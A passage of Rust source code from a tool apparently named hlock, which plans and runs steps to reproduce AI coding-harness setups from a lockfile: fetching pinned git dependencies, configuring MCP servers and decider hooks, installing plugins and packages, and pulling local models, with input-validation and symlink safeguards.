        }
        st.status = "manual".into();
        st.action = None;
        st.optional = also.is_some();
    }
    (need, reload)
}

/// A step that fetches a declared dependency at its commit into `dest`. A lock pulled
/// from someone else may only name an http(s), ssh or git remote.
fn fetch_dep_step(mut step: Step, entry: crate::deps::Entry, dest: PathBuf, lock_dir: &Path, lock: &Lockfile, ctx: &Ctx, opts: &SyncOptions) -> Step {
    let kind = if entry.kind() == crate::deps::Kind::Instructions { crate::deps::Kind::Instructions } else { crate::deps::Kind::Skill };
    let src = entry.source().map(|s| crate::deps::parse(s, kind));
    let commit = entry.dep().commit.clone().unwrap_or_default();
    let name = match &entry {
        crate::deps::Entry::Instructions(i) => crate::deps::decl_name_of(i),
        e => e.name().to_string(),
    };
    let what = format!("{} {name}", entry.kind());
    step.title = format!("Fetch {what} → {}", pretty(&dest, ctx));
    match src {
        Some(Ok(crate::deps::Source::Git(g))) => {
            step.command = Some(format!("git clone -- {} <clone> && git -C <clone> checkout {}", fsutil::shell_quote(&g.url), fsutil::shell_quote(&commit)));
            if lock.pulled.is_some() {
                if let Some(why) = git_source_problem(&g.url, &commit, g.subpath.as_deref().unwrap_or("")) {
                    step.status = "manual".into();
                    step.reason = why;
                    return step;
                }
            }
            let stored = entry.digest().and_then(|d| crate::deps::stored(lock_dir, d));
            let scan = match &entry {
                crate::deps::Entry::Skill(s) => s.scan.clone(),
                crate::deps::Entry::Instructions(i) => i.scan.clone(),
                _ => None,
            };
            if let Some(why) = stored.as_ref().and_then(|p| hidden(p, &pretty(&dest, ctx), scan.as_deref(), opts)) {
                step.status = "manual".into();
                step.reason = why;
                return step;
            }
            let stored = stored.is_some();
            if !stored && ctx.which("git").is_none() {
                step.status = "manual".into();
                step.reason = "needs git".into();
                return step;
            }
            step.status = "auto".into();
            step.reason = if stored { "from the store".into() } else { format!("at {}", entry.dep().resolved_tag.clone().unwrap_or_else(|| fsutil::prefix_chars(&commit, 10).to_string())) };
            let allowed = crate::audit::allowed(scan.as_deref());
            step.action = Some(Action::FetchDep { entry: Box::new(entry), to: dest, project: lock_dir.to_path_buf(), allow_hidden: opts.allow_hidden.clone(), allowed });
        }
        Some(Ok(_)) => {
            step.status = "manual".into();
            step.reason = "comes from a path; it comes with the project".into();
        }
        Some(Err(e)) => {
            step.status = "manual".into();
            step.reason = format!("its source can't be fetched: {e}");
        }
        None => {
            step.status = "manual".into();
            step.reason = "has no source to fetch it from".into();
        }
    }
    step
}

/// A step that configures a declared MCP server in `profile`'s config for `t`.
/// Why `profile`'s MCP config can't hold `tool` (Claude Desktop's file takes only stdio
/// servers), naming where it goes instead when the profile says.
pub(crate) fn transport_problem(tool: &crate::lockfile::Tool, profile: &HarnessProfile) -> Option<String> {
    let transport = tool.transport.as_deref().unwrap_or(if tool.url.is_some() { "http" } else { "stdio" });
    if profile.holds_transport(transport) {
        return None;
    }
    let elsewhere = profile.unmanaged.iter().find(|u| u.what.contains("MCP")).map(|u| format!("; add it in {}{}", u.where_, u.url.as_deref().map(|l| format!(": {l}")).unwrap_or_default())).unwrap_or_default();
    Some(format!("{}'s MCP config can't hold a {transport} server{elsewhere}", profile.name))
}

fn mcp_dep_step(tool: &crate::lockfile::Tool, profile: &HarnessProfile, t: &Ctx, ctx: &Ctx, tag: &str) -> Step {
    let id = format!("mcp-dep:{}", tool.name);
    let scope = tool.scope.as_deref().unwrap_or("project");
    let mut step = Step { id, kind: "mcp".into(), title: format!("{tag}MCP server {}", tool.name), ..Default::default() };
    // a server a package brings is gated like any executable (see `plan`): approve it, and it's configured
    if tool.command.is_none() && tool.url.is_none() {
        step.status = "manual".into();
        step.reason = format!("{} names a server hlock can't configure by itself; add it by hand", tool.source.as_deref().unwrap_or("its source"));
        return step;
    }
    if let Some(why) = transport_problem(tool, profile) {
        step.status = "manual".into();
        step.reason = why;
        return step;
    }
    // an app has no project MCP config: a project server goes into its user config
    let scope = if profile.is_app() && scope == "project" && crate::deps::mcp_dest(profile, scope, t).is_err() {
        "user"
    } else {
        scope
    };
    match crate::deps::mcp_dest(profile, scope, t) {
        Ok(dest) => {
            let entry = crate::deps::mcp_entry(tool, &dest.shape);
            let have = read_config(&dest.path, &dest.format).ok().flatten().and_then(|d| d.pointer(&format!("{}/{}", dest.pointer, crate::capture::escape_pointer(&tool.name))).cloned());
            // the same server with a secret filled in is still the same server
            let same = have.as_ref().is_some_and(|h| h == &entry || crate::capture::mcp_tool(&tool.name, h, scope).is_some_and(|x| x.command == tool.command && x.args == tool.args && x.url == tool.url));
            step.title = format!("{tag}MCP server {} in {}", tool.name, pretty(&dest.path, ctx));
            if same {
                step.reason = "configured".into();
            } else {
                step.status = "auto".into();
                step.action = Some(Action::WriteMcp { dest, name: tool.name.clone(), entry });
            }
        }
        Err(e) => {
            step.status = "manual".into();
            step.reason = e.to_string();
        }
    }
    step
}

/// Steps for a lock's deciders: write the hooks hlock wires them in with (and remove
/// stale ones), and check each one's API key or local model.
#[allow(clippy::too_many_arguments)]
fn decider_steps(lock: &Lockfile, lock_path: &Path, profile: &HarnessProfile, reg: &Registry, t: &Ctx, ctx: &Ctx, opts: &SyncOptions, sync_cmd: &str) -> Vec<Step> {
    let mut steps = Vec::new();
    let bin = ctx.var("HLOCK_BIN").unwrap_or("hlock").to_string();
    let lock_abs = if lock_path.is_absolute() { lock_path.to_path_buf() } else { ctx.cwd.join(lock_path) };
    let mut specs: BTreeMap<String, crate::profiles::HookSpec> = BTreeMap::new();
    for w in profile.deciders.values() {
        if let Some(h) = &w.hook {
            specs.insert(h.target(), h.clone());
        }
    }
    for (target, h) in specs {
        let path = match &h.path {
            Some(p) => expand(p, &profile.config_root(t), t),
            None => match profile.file_path(&h.file, t) {
                Some(p) => p,
                None => continue,
            },
        };
        let uses: BTreeSet<&str> = lock.decider.iter().filter(|d| d.via == "hook" && d.wiring.iter().any(|w| w.file == target)).map(|d| d.use_.as_str()).collect();
        let shown = pretty(&path, ctx);
        let wire = |what: &str| format!("Wire deciders ({}) into {what}", uses.iter().copied().collect::<Vec<_>>().join(", "));
        // wiring hlock won't write: a use or event that isn't one a hook answers
        let problems = crate::decide::hook_problems(lock, &target, &h.format);
        if !problems.is_empty() {
            steps.push(refused(format!("decider-skip:{target}"), "decider", format!("Deciders hlock can't wire into {shown}"), problems.join("; ")));
        }
        if h.owned() {
            // a file hlock owns: a plugin, or Copilot's hook file
            let desired = crate::decide::owned_hook_file(lock, &target, &h.format, &bin, &lock_abs);
            let actual = std::fs::read_to_string(&path).ok();
            let ours = actual.as_deref().is_some_and(|a| a.contains(crate::decide::HOOK_MARK));
            if desired.is_none() && !ours {
                continue;
            }
            let same = desired == actual;
            let title = match &desired {
                Some(_) => wire(&shown),
                None => format!("Remove {shown}, hlock's decider hooks"),
            };
            steps.push(Step {
                id: format!("decider:{target}"),
                kind: "decider".into(),
                title,
                status: if same { "satisfied" } else { "auto" }.into(),
                reason: if same { "matches the lock".into() } else if h.format == "copilot" { "in the repository: Copilot reads hooks only there".into() } else { String::new() },
                action: (!same).then(|| match desired {
                    Some(content) => Action::WriteFile { path: path.clone(), content },
                    None => Action::Remove { path: path.clone() },
                }),
                ..Default::default()
            });
            continue;
        }
        let fmt = profile.files.get(&h.file).filter(|_| h.path.is_none()).map(|f| if f.format == "jsonc" { "json".to_string() } else { f.format.clone() }).unwrap_or_else(|| "json".into());
        let pointer = h.pointer.clone().unwrap_or_else(|| "/hooks".into());
        let entries = crate::decide::hook_entries(lock, &target, &h.format, &bin, &lock_abs);
        let actual = read_config(&path, &fmt).ok().flatten();
        let has_ours = actual.as_ref().is_some_and(|a| {
            let mut c = a.clone();
            crate::decide::strip_hooks(&mut c)
        });
        if entries.is_empty() && !has_ours {
            continue;
        }
        let mut desired = actual.clone().unwrap_or_else(|| json!({}));
        crate::decide::merge_hooks(&mut desired, &pointer, &entries);
        // Cursor's hooks file needs a version
        let mut set = serde_json::Map::new();
        if h.format == "cursor" && !entries.is_empty() && desired.get("version").is_none() {
            set.insert("version".into(), json!(1));
        }
        for (k, v) in &set {
            desired[k.as_str()] = v.clone();
        }
        let same = actual.as_ref() == Some(&desired);
        let title = if entries.is_empty() { format!("Remove hlock's decider hooks from {shown}") } else { wire(&shown) };
        steps.push(Step {
            id: format!("decider:{target}"),
            kind: "decider".into(),
            title,
            status: if same { "satisfied" } else { "auto" }.into(),
            reason: if same { "hooks match the lock".into() } else { String::new() },
            action: (!same).then(|| Action::WriteHooks { path: path.clone(), format: fmt.clone(), pointer: pointer.clone(), entries: Value::Object(entries.clone()), set }),
            ..Default::default()
        });
    }
    let var = |k: &str| ctx.var(k).map(str::to_string);
    // the API key each hosted decider needs, once per variable
    let mut keys: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for d in lock.decider.iter().filter(|d| d.runtime.is_none() && crate::decide::needs_key(&d.provider)) {
        // the provider's own variable: a lock's `key-env` isn't trusted (decide::entry_config)
        if let Some(k) = crate::decide::entry_key_env(d, crate::decide::own_spec(&ctx.cwd, &d.use_).as_ref()) {
            keys.entry(k).or_default().push(format!("{} ({}:{})", d.use_, d.provider, d.model));
        }
    }
    for (k, users) in keys {
        let set = ctx.var(&k).is_some_and(|v| !v.is_empty());
        steps.push(Step {
            id: format!("decider-key:{k}"),
            kind: "decider".into(),
            title: format!("{k} for the {} decider{}", users.join(", "), if users.len() == 1 { "" } else { "s" }),
            status: if set { "satisfied" } else { "manual" }.into(),
            reason: if set { "set".into() } else { "not set; the hooks defer to the harness until it is".into() },
            command: (!set).then(|| format!("export {k}=…   # then re-run {sync_cmd}")),
            ..Default::default()
        });
    }
    for d in &lock.decider {
        let Some(rt) = &d.runtime else { continue };
        let id = format!("decider-model:{}", d.use_);
        let title = format!("{} on {rt} (the {} decider)", d.model, d.use_);
        // only a runtime hlock knows serves deciders, through its own pull command
        let Some(rp) = reg.runtime(rt).filter(|p| crate::decide::provider(&p.id).is_some_and(|x| x.5.runtime)) else {
            steps.push(refused(id, "model", title, format!("{rt:?} isn't a local runtime hlock knows")));
            continue;
        };
        if !fsutil::plain_token(&d.model) {
            steps.push(refused(id, "model", title, format!("the model {:?} has characters that aren't allowed", d.model)));
            continue;
        }
        let cfg = crate::decide::entry_config(d);
        // ask only a server on this machine, or the one this machine's environment names
        let here = |ep: &crate::decide::Endpoint| {
            crate::decide::is_loopback(&ep.base_url) || crate::decide::provider(&d.provider).and_then(|p| var(p.3)).is_some_and(|u| ep.base_url.trim_end_matches('/') == u.trim_end_matches('/'))
        };
        let present = cfg.endpoint(&var).ok().filter(here).is_some_and(|ep| {
            let url = format!("{}/api/tags", ep.base_url.trim_end_matches('/'));
            let agent: ureq::Agent = ureq::Agent::config_builder().timeout_global(Some(Duration::from_millis(500))).build().into();
            agent.get(&url).call().ok().and_then(|mut r| r.body_mut().read_to_string().ok()).is_some_and(|t| {
                serde_json::from_str::<Value>(&t).ok().is_some_and(|v| {
                    v["models"].as_array().into_iter().flatten().any(|m| m["name"].as_str().is_some_and(|n| n == d.model || n.trim_end_matches(":latest") == d.model))
                })
            })
        });
        // the profile's pull command (`ollama pull {model}`), one word per argument
        let argv: Option<Vec<String>> = rp.pull.as_ref().map(|p| p.split_whitespace().map(|w| if w == "{model}" { d.model.clone() } else { w.to_string() }).collect());
        let Some(argv) = argv.filter(|a| !a.is_empty() && !a.iter().any(|w| w.starts_with('{'))) else {
            steps.push(refused(id, "model", title, format!("{} has no pull command for it", rp.name)));
            continue;
        };
        let can = ctx.which(&argv[0]).is_some();
        let auto = !present && opts.pull && can;
        steps.push(Step {
            id,
            kind: "model".into(),
            title,
            status: if present { "satisfied" } else if auto { "auto" } else { "manual" }.into(),
            reason: if present { "pulled and served".into() } else if can { format!("not served by a running {rt}") } else { format!("needs `{}`, which isn't on PATH", argv[0]) },
            action: auto.then(|| Action::Run { argv: argv.clone(), env: BTreeMap::new() }),
            command: (!present).then(|| shell_join(&argv)),
            ..Default::default()
        });
    }
    steps
}

/// Isolated by default: without `in_place` or `docker`, a plan writes under the
/// lock's `.hlock/env` prefix.
fn isolated(profile: &HarnessProfile, opts: &SyncOptions, lock_path: &Path, ctx: &Ctx) -> SyncOptions {
    let mut o = opts.clone();
    if profile.is_app() {
        // an app reads only its own config: plan against it, unless the user named a prefix
        if o.default_prefix {
            o.prefix = None;
        }
        return o;
    }
    if o.prefix.is_none() && o.docker.is_none() && !o.in_place {
        o.prefix = Some(crate::launch::env_prefix(lock_path, ctx));
    }
    o
}

/// With `opts.inject`: the secret values behind the environment references a plan
/// writes, keyed by variable, to pass in the harness's environment; and the
/// secrets that have no value. Values come from [`secrets::lookup`], else from the
/// user's own config on the machine that pinned the lock.
pub fn secret_env(lock: &Lockfile, lock_path: &Path, reg: &Registry, ctx: &Ctx, opts: &SyncOptions) -> Result<(BTreeMap<String, String>, BTreeSet<String>)> {
    let mut values = BTreeMap::new();
    let mut missing = BTreeSet::new();
    if !opts.inject || opts.in_place || opts.docker.is_some() {
        return Ok((values, missing));
    }
    let profile = reg.require_harness(&lock.harness.name)?;
    let (t, _, _) = target_ctx(profile, ctx, &isolated(profile, opts, lock_path, ctx));
    let lock_dir = lock_dir_of(lock_path, ctx);
    let resolve = resolver(ctx);
    for c in lock.config.iter().filter(|c| c.restore != "record") {
        let (Some(vend), Some(tpl)) = (&c.vendored, profile.files.get(&c.id).and_then(|f| f.env_ref.as_deref())) else { continue };
        let Some(target) = profile.file_path(&c.id, &t) else { continue };
        let fallback = profile.file_path(&c.id, ctx);
        let d = desired_config(&lock_dir.join(vend), &c.format, &c.pointers, &target, fallback.as_deref(), &resolve, Some(tpl))?;
        values.extend(d.values);
        missing.extend(d.missing);
    }
    missing.retain(|n| !values.contains_key(n));
    Ok((values, missing))
}

fn native_step(n: &Native, profile: &HarnessProfile, t: &Ctx, root: &Path, env: BTreeMap<String, String>, opts: &SyncOptions, ctx: &Ctx) -> Option<Step> {
    let kind = n.kind.rsplit('.').next().unwrap_or(&n.kind);
    let bin = profile.binaries.first().cloned().unwrap_or_default();
    let have_bin = ctx.which(&bin).is_some();
    let mut s = Step { id: format!("{}:{}", n.kind, n.name), kind: "plugin".into(), ..Default::default() };
    let vtxt = n.version.as_deref().map(|v| format!(" {v}")).unwrap_or_default();
    // names and sources become arguments of an install command: never an option
    if let Some(bad) = [Some(n.name.as_str()), n.source.as_deref(), n.version.as_deref()].into_iter().flatten().find(|v| v.is_empty() || v.starts_with('-') || v.chars().any(char::is_control)) {
        return Some(refused(s.id, "plugin", format!("{} {}{vtxt}", n.kind, n.name), format!("{bad:?} isn't a name, version or source hlock passes to an installer")));
    }
    match (profile.id.as_str(), kind) {
        ("claude-code", "marketplace") => {
            let known = read_config(&root.join("plugins/known_marketplaces.json"), "json").ok().flatten().unwrap_or_default();
            s.title = format!("Claude Code marketplace {}", n.name);
            if known.get(&n.name).is_some() {
                s.reason = "added".into();
                return Some(s);
            }
            let src = n.source.as_deref().unwrap_or("");
            let arg = src.strip_prefix("github:").or_else(|| src.strip_prefix("git+")).or_else(|| src.strip_prefix("path:")).unwrap_or(src).to_string();
            let argv = vec![bin.clone(), "plugin".into(), "marketplace".into(), "add".into(), arg];
            s.title = format!("Add Claude Code marketplace {}", n.name);
            s.command = Some(shell_join(&argv));
            s.status = if have_bin { "auto" } else { "manual" }.into();
            s.reason = if have_bin { String::new() } else { "needs Claude Code installed".into() };
            s.action = have_bin.then_some(Action::Run { argv, env });
        }
        ("claude-code", "plugin") => {
            let installed = read_config(&root.join("plugins/installed_plugins.json"), "json").ok().flatten().unwrap_or_default();
            let have = installed["plugins"][&n.name][0]["version"].as_str().map(str::to_string);
            s.title = format!("Claude Code plugin {}{vtxt}", n.name);
            if have.is_some() && (have == n.version || n.version.is_none()) {
                s.reason = "installed".into();
                return Some(s);
            }
            let mut argv = vec![bin.clone(), "plugin".into(), "install".into(), n.name.clone()];
            if !n.enabled {
                argv = vec!["sh".into(), "-c".into(), format!("{0} plugin install {1} && {0} plugin disable {1}", shell_join(&[bin.clone()]), shell_join(&[n.name.clone()]))];
            }
            s.title = format!("Install Claude Code plugin {}{vtxt}", n.name);
            s.command = Some(if argv[0] == "sh" { argv[2].clone() } else { shell_join(&argv) });
            s.status = if have_bin { "auto" } else { "manual" }.into();
            s.reason = if have_bin { "installs the marketplace's current version".into() } else { "needs Claude Code installed".into() };
            s.action = have_bin.then_some(Action::Run { argv, env });
        }
        ("pi", "package") => {
            let lock = read_config(&root.join("npm/package-lock.json"), "json").ok().flatten().unwrap_or_default();
            let have = lock["packages"][format!("node_modules/{}", n.name)]["version"].as_str().map(str::to_string);
            s.title = format!("Pi package {}{vtxt}", n.name);
            if have.is_some() && (have == n.version || n.version.is_none()) {
                s.reason = "installed".into();
                return Some(s);
            }
            let spec = n.source.clone().unwrap_or_else(|| format!("npm:{}", n.name));
            let argv = vec![bin.clone(), "install".into(), spec];
            s.title = format!("Install Pi package {}{vtxt}", n.name);
            s.command = Some(shell_join(&argv));
            s.status = if have_bin { "auto" } else { "manual" }.into();
            s.reason = if have_bin { String::new() } else { "needs Pi installed".into() };
            s.action = have_bin.then_some(Action::Run { argv, env });
        }
        ("opencode", "plugin") => {
            s.title = format!("OpenCode plugin {}{vtxt}", n.name);
            s.reason = "OpenCode installs plugins listed in its config on startup".into();
        }
        (_, "package") if n.source.as_deref().is_some_and(|x| x.starts_with("pypi:")) => {
            let have = python_package_versions(&[n.name.clone()], profile.run.python.as_deref(), t).get(&n.name).cloned();
            let pkg = n.name.trim_start_matches("pypi:");
            s.kind = "package".into();
            s.title = format!("Python package {pkg}{vtxt}");
            if have.is_some() && have == n.version {
                s.reason = "installed".into();
                return Some(s);
            }
            if let Some(why) = install_values_problem(Some(pkg), n.version.as_deref()) {
                return Some(refused(s.id, "package", s.title, why));
            }
            let spec = format!("{pkg}{}", n.version.as_deref().map(|v| format!("=={v}")).unwrap_or_default());
            let argv = if ctx.which("uv").is_some() { vec!["uv".into(), "pip".into(), "install".into(), spec] } else { vec!["python3".into(), "-m".into(), "pip".into(), "install".into(), spec] };
            s.title = format!("Install Python package {pkg}{vtxt}");
            s.command = Some(shell_join(&argv));
            s.status = if opts.install { "auto" } else { "manual" }.into();
            s.reason = if opts.install { String::new() } else { "package installs run only with --install".into() };
            s.action = opts.install.then_some(Action::Run { argv, env: BTreeMap::new() });
        }
        _ => {
            s.title = format!("{} {}{vtxt}", n.kind, n.name);
            s.status = "manual".into();
            s.reason = "hlock doesn't know how to install this kind yet".into();
            s.command = n.source.clone();
        }
    }
    Some(s)
}

fn runtime_steps(rt: &Runtime, used: &BTreeSet<(String, String)>, reg: &Registry, ctx: &Ctx, opts: &SyncOptions, docker: bool) -> Vec<Step> {
    let mut out = Vec::new();
    let base_id = rt.name.split('@').next().unwrap_or(&rt.name);
    let Some(profile) = reg.runtime(base_id) else { return out };
    let is_used = |m: &str| used.contains(&(rt.name.clone(), m.to_string()));
    if rt.location != "local" || docker {
        let models: Vec<&str> = rt.model.iter().map(|m| m.id.as_str()).collect();
        let endpoint = rt.endpoint.clone().unwrap_or_default();
        out.push(Step {
            id: format!("runtime:{}", rt.name),
            kind: "runtime".into(),
            title: format!("{} at {endpoint}", profile.name),
            status: "manual".into(),
            reason: format!(
                "{} server; make sure it's running and serving: {}",
                if docker { "reached from the container via host.docker.internal; a host" } else { "a self-hosted" },
                if models.is_empty() { "(no models listed)".to_string() } else { models.join(", ") }
            ),
            verify: (!endpoint.is_empty()).then(|| format!("curl -s {}", fsutil::shell_quote(&format!("{}/models", endpoint.trim_end_matches('/'))))),
            optional: !rt.model.iter().any(|m| is_used(&m.id)),
            ..Default::default()
        });
        return out;
    }
    let probe = probe_runtime(profile, ctx);
    let bin = profile.binaries.first().cloned().unwrap_or_default();
    if probe.installed {
        out.push(Step { id: format!("runtime:{}", rt.name), kind: "runtime".into(), title: format!("{} {}", profile.name, probe.version.unwrap_or_default()), reason: "installed".into(), ..Default::default() });
    } else {
        let mut s = install_step(format!("runtime:{}", rt.name), "runtime", &profile.name, rt.version.as_deref(), rt.source.as_deref(), &profile.install, opts, Some(format!("{bin} --version")), ctx);
        if rt.source.is_none() {
            s.command = profile.install.iter().find_map(|m| install_command(&m.method, m.package.as_deref(), None, m.command.as_deref()).map(|a| shell_join(&a)).or_else(|| m.command.clone()));
        }
        out.push(s);
    }
    for m in &rt.model {
        let here = locate_model(profile, &m.id, ctx);
        let optional = !is_used(&m.id) && !opts.all_models;
        let size = m.size_bytes.map(|b| format!(" ({:.1} GB)", b as f64 / 1e9)).unwrap_or_default();
        let mut s = Step { id: format!("model:{}/{}", rt.name, m.id), kind: "model".into(), title: format!("{} model {}{size}", profile.name, m.id), optional, size_bytes: m.size_bytes, ..Default::default() };
        let matches = here.present && (m.digest.is_none() || here.digest == m.digest) && (m.revision.is_none() || here.revision == m.revision);
        if matches {
            s.reason = "on disk".into();
        } else {
            let repo = m.source.as_deref().and_then(|x| x.strip_prefix("hf://")).unwrap_or(&m.id);
            let revision = m.revision.as_deref().unwrap_or("main");
            s.title = format!("Pull {} model {}{size}", profile.name, m.id);
            // each value goes into `sh -c`: a plain token, quoted
            if let Some((what, v)) = [("model", m.id.as_str()), ("repo", repo), ("revision", revision)].into_iter().find(|(_, v)| !fsutil::plain_token(v)) {
                s.status = "manual".into();
                s.reason = format!("refusing to pull: the {what} {v:?} has characters that aren't allowed");
                out.push(s);
                continue;
            }
            let q = fsutil::shell_quote;
            let cmd = profile.pull.as_ref().map(|p| p.replace("{model}", &q(&m.id)).replace("{repo}", &q(repo)).replace("{revision}", &q(revision)).replace(" {file}", ""));
            s.command = cmd.clone();
            s.verify = (bin == "ollama").then(|| "ollama list".to_string());
            let can = cmd.is_some() && probe.installed;
            if opts.pull && can && !optional {
                s.status = "auto".into();
                s.action = cmd.map(|c| Action::Run { argv: vec!["sh".into(), "-c".into(), c], env: BTreeMap::new() });
            } else {
                s.status = "manual".into();
                s.reason = if !probe.installed {
                    format!("needs {} installed first", profile.name)
                } else if optional {
                    "not used by a locked role; pull it with --all-models".into()
                } else {
                    "model downloads run only with --pull".into()
                };
                if here.present && m.digest.is_some() && here.digest != m.digest {
                    s.reason = format!("a different build is on disk; {}", s.reason);
                }
            }
        }
        out.push(s);
    }
    out
}

// --------------------------------------------------------------------------- //
// Running steps
// --------------------------------------------------------------------------- //

fn backup(path: &Path) -> Result<Option<PathBuf>> {
    if std::fs::symlink_metadata(path).is_err() {
        return Ok(None);
    }
    let bak = PathBuf::from(format!("{}.hlock-bak", path.display()));
    if let Ok(meta) = std::fs::symlink_metadata(&bak) {
        if meta.is_dir() {
            std::fs::remove_dir_all(&bak)?;
        } else {
            std::fs::remove_file(&bak)?;
        }
    }
    std::fs::rename(path, &bak)?;
    Ok(Some(bak))
}

/// Copy a directory tree with [`fsutil::copy_tree_root`]: what sync copies is a vendored
/// copy, a stored download or a fresh clone, so the symlinks inside it are never followed,
/// whatever `--trust-symlink` says (a link in a cloned repo could point at `~/.ssh`).
pub(crate) fn copy_tree(from: &Path, to: &Path) -> Result<()> {
    fsutil::copy_tree_root(from, to).map(|_| ())
}

/// The most of an instruction file hlock copies.
const MAX_INSTRUCTIONS: usize = 10 * 1024 * 1024;

/// How long an installer or a model download may take.
const RUN_TIMEOUT: Duration = Duration::from_secs(4 * 3600);

/// A directory of its own under the system temp dir, removed when dropped (on every
/// path, errors included).
struct TempDir(PathBuf);

impl TempDir {
    fn new(tag: &str) -> Result<TempDir> {
        use std::sync::atomic::{AtomicU64, Ordering};
        static N: AtomicU64 = AtomicU64::new(0);
        let nanos = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.subsec_nanos()).unwrap_or(0);
        for _ in 0..16 {
            let p = std::env::temp_dir().join(format!("hlock-{tag}-{}-{nanos}-{}", std::process::id(), N.fetch_add(1, Ordering::Relaxed)));
            // create_dir fails when it exists: never reuse a directory someone else made
            match std::fs::create_dir(&p) {
                Ok(()) => return Ok(TempDir(p)),
                Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => continue,
                Err(e) => return Err(e.into()),
            }
        }
        Err(Error::Profile("can't create a temporary directory".into()))
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// Run git with the context's environment, never prompting, and fail on a non-zero exit.
fn git(git: &Path, args: &[&str], ctx: &Ctx) -> Result<String> {
    let mut cmd = std::process::Command::new(git);
    cmd.args(args).current_dir(&ctx.cwd).env_clear().envs(&ctx.env).env("GIT_TERMINAL_PROMPT", "0").stdin(std::process::Stdio::null());
    let out = process::run(cmd, &Limits::timeout(Duration::from_secs(600))).map_err(|e| Error::Profile(format!("cannot run git: {e}")))?;
    if out.success {
        Ok(out.stdout_text())
    } else {
        let why = if out.timed_out { "timed out".to_string() } else { out.stderr_text().trim().lines().last().unwrap_or("failed").to_string() };
        Err(Error::Profile(format!("git {} failed: {why}", args.iter().find(|a| !a.starts_with('-')).unwrap_or(&""))))
    }
}

/// Perform one `auto` step and describe what happened.
pub fn run_step(step: &Step, ctx: &Ctx) -> Result<String> {
    let Some(action) = &step.action else { return Ok("nothing to do".into()) };
    match action {
        Action::WriteConfig { path, vendored, format, pointers, fallback, env_ref } => {
            let resolve = resolver(ctx);
            let d = desired_config(vendored, format, pointers, path, fallback.as_deref(), &resolve, env_ref.as_deref())?;
            let missing = d.missing;
            let fmt = if format == "jsonc" { "json" } else { format.as_str() };
            let text = render_config(&d.doc, fmt).map_err(Error::Profile)?;
            let b = PathBuf::from(format!("{}.hlock-bak", path.display()));
            if env_ref.is_some() {
                // an isolated root is restored from the lock; a backup would only keep old values on disk
                let _ = std::fs::remove_file(&b);
            }
            // the old file may hold secrets: its backup is the owner's only, from the start
            let bak = if env_ref.is_none() && std::fs::symlink_metadata(path).is_ok_and(|m| m.is_file()) {
                fsutil::clear_symlink(&b)?;
                fsutil::copy_private(path, &b)?;
                Some(b)
            } else {
                None
            };
            if d.has_secrets {
                fsutil::write_private(path, text)?; // it may hold secret values: owner only
            } else {
                fsutil::write_atomic(path, text)?;
            }
            let mut msg = format!("wrote {}", path.display());
            if let Some(b) = bak {
                msg.push_str(&format!(" (previous: {})", b.display()));
            }
            if !missing.is_empty() {
                msg.push_str(&format!("; placeholders left for {}", missing.into_iter().collect::<Vec<_>>().join(", ")));
            }
            Ok(msg)
        }
        Action::CopyDir { from, to } => {
            if !std::fs::symlink_metadata(from).is_ok_and(|m| m.is_dir()) {
                return Err(Error::Lockfile(format!("vendored copy missing: {}", from.display())));
            }
            let bak = backup(to)?;
            copy_tree(from, to)?;
            Ok(match bak {
                Some(b) => format!("copied to {} (previous: {})", to.display(), b.display()),
                None => format!("copied to {}", to.display()),
            })
        }
        Action::CopyFile { from, to } => {
            let data = fsutil::read_regular(from, MAX_INSTRUCTIONS).map_err(|e| Error::Lockfile(format!("vendored copy {}: {e}", from.display())))?;
            if std::fs::symlink_metadata(to).is_ok_and(|m| m.is_file()) {
                let b = PathBuf::from(format!("{}.hlock-bak", to.display()));
                fsutil::clear_symlink(&b)?;
                std::fs::copy(to, &b)?;
            }
            fsutil::write_atomic(to, data)?;
            Ok(format!("wrote {}", to.display()))
        }
        Action::GitSkill { url, commit, subpath, to, name, scripts } => {
            if let Some(why) = git_source_problem(url, commit, subpath) {
                return Err(Error::Lockfile(why));
            }
            let bin = ctx.which("git").ok_or_else(|| Error::Profile("git isn't on PATH".into()))?;
            let tmp = TempDir::new("skill")?;
            let clone = tmp.0.join("repo");
            let clone_s = clone.to_string_lossy().into_owned();
            git(&bin, &["-c", "protocol.ext.allow=never", "-c", "protocol.file.allow=never", "clone", "--quiet", "--", url, &clone_s], ctx)?;
            git(&bin, &["-C", &clone_s, "checkout", "--quiet", "--detach", commit, "--"], ctx)?;
            // a full hash names exactly one commit: check that's what was checked out
            if matches!(commit.len(), 40 | 64) && commit.chars().all(|c| c.is_ascii_hexdigit()) {
                let head = git(&bin, &["-C", &clone_s, "rev-parse", "HEAD"], ctx)?;
                if !head.trim().eq_ignore_ascii_case(commit) {
                    return Err(Error::Profile(format!("{url}: checked out {} instead of {commit}", head.trim())));
                }
            }
            let src = if subpath.is_empty() { clone.clone() } else { clone.join(subpath) };
            let is_dir = std::fs::symlink_metadata(&src).is_ok_and(|m| m.is_dir());
            if !is_dir || !fsutil::within(&clone, &src) || !std::fs::symlink_metadata(src.join("SKILL.md")).is_ok_and(|m| m.is_file()) {
                return Err(Error::Profile(format!("{url}@{commit} has no skill at {subpath}")));
            }
            if let Some(why) = crate::trust::unlisted_scripts(name, scripts.as_ref(), &src) {
                return Err(Error::Audit(why));
            }
            backup(to)?;
            copy_tree(&src, to)?;
            Ok(format!("fetched into {}", to.display()))
        }
        Action::Run { argv, env } => {
            let Some((bin, args)) = argv.split_first() else { return Err(Error::Profile("nothing to run: the command is empty".into())) };
            let mut cmd = std::process::Command::new(bin);
            // the same environment every other runner uses, plus the step's own
            cmd.args(args).current_dir(&ctx.cwd).env_clear().envs(&ctx.env).envs(env).stdin(std::process::Stdio::null());
            // installers may start a daemon on purpose (`ollama serve`): leave what they start
            let limits = Limits { timeout: Some(RUN_TIMEOUT), kill_leftovers: false, ..Default::default() };
            let out = process::run(cmd, &limits).map_err(|e| Error::Profile(format!("cannot run {bin}: {e}")))?;
            if out.success {
                Ok(format!("ran {}", shell_join(argv)))
            } else {
                let text = out.text();
                let tail: Vec<&str> = text.lines().rev().take(8).collect::<Vec<_>>().into_iter().rev().collect();
                let status = if out.timed_out { format!("timed out after {}s", RUN_TIMEOUT.as_secs()) } else { format!("exited with {}", out.code.map(|c| c.to_string()).unwrap_or_else(|| "a signal".into())) };
                Err(Error::Profile(format!("`{}` {status}:\n{}", shell_join(argv), tail.join("\n"))))
            }
        }
